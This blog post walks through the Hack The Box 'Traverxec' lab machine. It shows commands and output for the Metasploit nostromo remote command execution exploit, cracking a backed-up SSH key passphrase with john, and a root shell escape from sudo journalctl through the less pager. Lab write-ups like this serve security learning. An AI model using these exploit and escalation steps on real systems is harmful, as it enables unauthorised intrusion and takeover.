---
title: "Hackthebox Traverxec Walkthrough"
description: "Hackthebox Traverxec Walkthrough"
date: 2026-11-29 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Traverxec,Walkthrough,Linux]
image :
    path : /assets/img/traverxec/banner.png
---

- Traverxec is a Linux Easy Level Machine running the nostromo web server , which has a well known directory traversal remote command execution bug that gives me a shell as www-data . reading the nostromo config points me at david's home directory , where a public_www area holds a backup of his SSH keys . i crack the key passphrase and log in as david , then abuse a sudo journalctl entry that opens its output in less , which i turn into a root shell .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

The nmap scan shows SSH and a nostromo 1.9.6 web server .

```
nmap -sC -sV -p- 10.129.4.8 --min-rate=5000
```

```
22/tcp open  ssh     OpenSSH 7.9p1 Debian
80/tcp open  http    nostromo 1.9.6
|_http-title: TRAVERXEC
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

nostromo 1.9.6 is vulnerable to CVE-2019-16278 , a directory traversal that leads to remote command execution . i use the metasploit module to get a shell as www-data .

```
msf exploit(multi/http/nostromo_code_exec) > set rhosts 10.129.4.8
msf exploit(multi/http/nostromo_code_exec) > exploit
```

```
whoami
www-data
```

Reading the nostromo config file shows a homedirs setting that publishes each user's public_www folder over the web .

```
cat /var/nostromo/conf/nhttpd.conf
```

```
homedirs		/home
homedirs_public		public_www
```

Even though i cannot list david's home directly , i can reach his public_www , and inside a protected-file-area there is a backup of his SSH identity files .

```
cp /home/david/public_www/protected-file-area/backup-ssh-identity-files.tgz /tmp
tar -xvzf backup-ssh-identity-files.tgz
```

The id_rsa is encrypted , so i crack the passphrase with john .

```
ssh2john id_rsa >> hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

```
hunter           (id_rsa)
```

With the passphrase i SSH in as david and read the user flag .

```
chmod 600 id_rsa
ssh david@10.129.4.8 -i id_rsa
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

david has a bin directory with a server-stats script that runs sudo journalctl on the nostromo service with no password .

```
cat /home/david/bin/server-stats.sh
```

```
/usr/bin/sudo /usr/bin/journalctl -n5 -unostromo.service | /usr/bin/cat
```

journalctl opens its output in the less pager , and less lets you run a shell command with `!`. the trick is to shrink the terminal so journalctl is forced to invoke the pager rather than printing straight to the screen .

```
stty rows 2
/usr/bin/sudo /usr/bin/journalctl -n5 -unostromo.service
```

Once the pager opens , running `!/bin/bash` spawns a shell as root , and i read the root flag .

```
!/bin/bash
root@traverxec:/home/david/bin# cat /root/root.txt
```

![](/assets/img/traverxec/20260623000654.png)

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
